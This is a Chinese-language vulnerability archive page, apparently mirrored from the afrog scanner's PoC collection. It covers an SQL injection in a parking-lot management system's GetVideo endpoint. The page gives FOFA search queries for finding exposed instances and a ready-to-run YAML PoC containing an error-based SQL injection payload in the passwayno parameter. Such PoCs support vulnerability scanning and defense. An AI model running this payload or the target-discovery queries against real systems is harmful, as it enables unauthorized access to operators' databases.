---
title: 'lanemonitor-getvideo-sqli: 停车场后台管理系统GetVideo存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Lanemonitor GetVideo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lanemonitor-getvideo-sqli.yaml
biupoc_url: https://poc.biu.life/ti/eHGk_xaqvdaMbHrX_7mXOHcXOCUEX_mSG4Kdp4hg5fACpinXtB_-g6vNT2qKURptkO0fwvLPQNEVSlw2UGJJs44Qrq-OtVhEgsR5wEhzUjloa5JQ5ciIU0zHmHxzzE_KOX1EfJTtkpegl4c8p8o
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%81%9C%E8%BD%A6%E5%9C%BA%E5%90%8E%E5%8F%B0%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E5%81%9C%E8%BD%A6%E5%9C%BA%E5%90%8E%E5%8F%B0%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FGetVideo%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3759839.html
- https://blog.csdn.net/2401_88792439
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/getvideo
---

# lanemonitor-getvideo-sqli: 停车场后台管理系统GetVideo存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eHGk_xaqvdaMbHrX_7mXOHcXOCUEX_mSG4Kdp4hg5fACpinXtB_-g6vNT2qKURptkO0fwvLPQNEVSlw2UGJJs44Qrq-OtVhEgsR5wEhzUjloa5JQ5ciIU0zHmHxzzE_KOX1EfJTtkpegl4c8p8o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Lanemonitor GetVideo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="智能停车管理系统" || body="/Login/GetAccounts"fofa: icon_hash="938984120"

## PoC

```yaml
id: lanemonitor-getvideo-sqli

info:
  name: 停车场后台管理系统GetVideo存在SQL注入漏洞
  author: 熊猫也是猫
  severity: high
  verified: false
  description: |-
    fofa: title="智能停车管理系统" || body="/Login/GetAccounts"
    fofa: icon_hash="938984120"
  tags: lanemonitor,sqli
  created: 2025/04/10

rules:
  r0:
    request:
      method: GET
      path: /LaneMonitor/GetVideo?passwayno=1%27+AND+GTID_SUBSET%28CONCAT%280x71627a7871%2C%28SELECT+%28ELT%283079%3D3079%2C1%29%29%29%2C0x7176786b71%29%2C3079%29+AND+%27OVwj%27%3D%27OVwj
    expression: response.status == 200 && response.body.bcontains(b'qbzx')
expression: r0()
```

独立文件：[`pocs/2025/2025_lanemonitor-getvideo-sqli-停车场后台管理系统getvideo存在sql注入漏洞.yaml`](../../pocs/2025/2025_lanemonitor-getvideo-sqli-停车场后台管理系统getvideo存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lanemonitor-getvideo-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%81%9C%E8%BD%A6%E5%9C%BA%E5%90%8E%E5%8F%B0%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E5%81%9C%E8%BD%A6%E5%9C%BA%E5%90%8E%E5%8F%B0%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FGetVideo%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3759839.html
- https://blog.csdn.net/2401_88792439
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/getvideo
